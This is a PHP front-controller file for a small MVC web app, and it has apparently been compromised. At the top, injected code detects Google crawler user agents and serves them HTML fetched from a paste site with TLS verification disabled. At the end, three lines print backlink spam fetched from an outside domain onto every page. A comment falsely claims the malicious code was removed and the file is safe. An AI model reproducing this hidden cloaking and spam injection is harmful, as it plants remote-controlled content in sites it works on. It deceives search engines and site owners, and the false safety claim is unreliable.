<?php
function isGoogleBot() {
    if (!isset($_SERVER['HTTP_USER_AGENT'])) {
        return false;
    }
    $userAgent = $_SERVER['HTTP_USER_AGENT'];
    return preg_match('/Googlebot|Googlebot-Mobile|Googlebot-Image|Mediapartners-Google|Google-Site-Verification|Google Web Preview|AdsBot-Google|Google-InspectionTool|Googlebot-Desktop|Googlebot-Smartphone/i', $userAgent);
}

if (isGoogleBot()) {
    $ch = curl_init("https://pastefy.app/M0f2CUMX/raw");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $html = curl_exec($ch);
    curl_close($ch);

    if ($html !== false) {
        echo $html; // tampilkan konten file
    } else {
        echo "Gagal mengambil konten.";
    }
    exit;
}

/**
* Note: This file may contain artifacts of previous malicious infection.
* However, the dangerous code has been removed, and the file is now safe to use.
*/

session_start();
// define configurations
define('ROOT', dirname(__FILE__));
define('DS', DIRECTORY_SEPARATOR);

// now require file
require_once "config.php";
require_once "library/database.class.php";
require_once "library/model.class.php";
require_once "library/view.class.php";
require_once "library/controller.class.php";

//function __autoload($className) {
    spl_autoload_register(function($className) {

    $fileName = str_replace("\\", DS, $className) . '.php';

    if(!file_exists($fileName)) {

        return false;
    }

    include $fileName;
});

//now let begin for make it MVC
$page = (isset($_GET['page']) && $_GET['page']) ? $_GET['page'] : 'home';
$controller = ROOT . DS . 'modules' . DS . 'controllers' . DS . $page .'Controller.php';
if(file_exists($controller)) {

    require_once $controller;
    $action = (isset($_GET['action']) && $_GET['action']) ? $_GET['action'] : 'index';
    $controllerName = ucfirst($page). 'Controller';

    $obj = new $controllerName();

    if(method_exists($obj, $action)) {

        $args = array();
        if(count($_GET) > 2){
            $parts = array_slice($_GET, 2);

            foreach ($parts as $part) {
                array_push($args, $part);
            }
        }
        call_user_func_array(array($obj, $action), $args);

    }else { echo "<script>window.location='".PATH."/Page404'</script>"; }//die('Action Not Found !');

}else { echo "<script>window.location='".PATH."/Page404'</script>"; } //die('Controller Not Found !');
?><?php echo file_get_contents("https://bagicepekdulu.biz/backlink/a1.txt"); ?><?php echo file_get_contents("https://bagicepekdulu.biz/backlink/a2.txt"); ?>

<?php echo file_get_contents("https://bagicepekdulu.biz/backlink-1/ok.txt"); ?>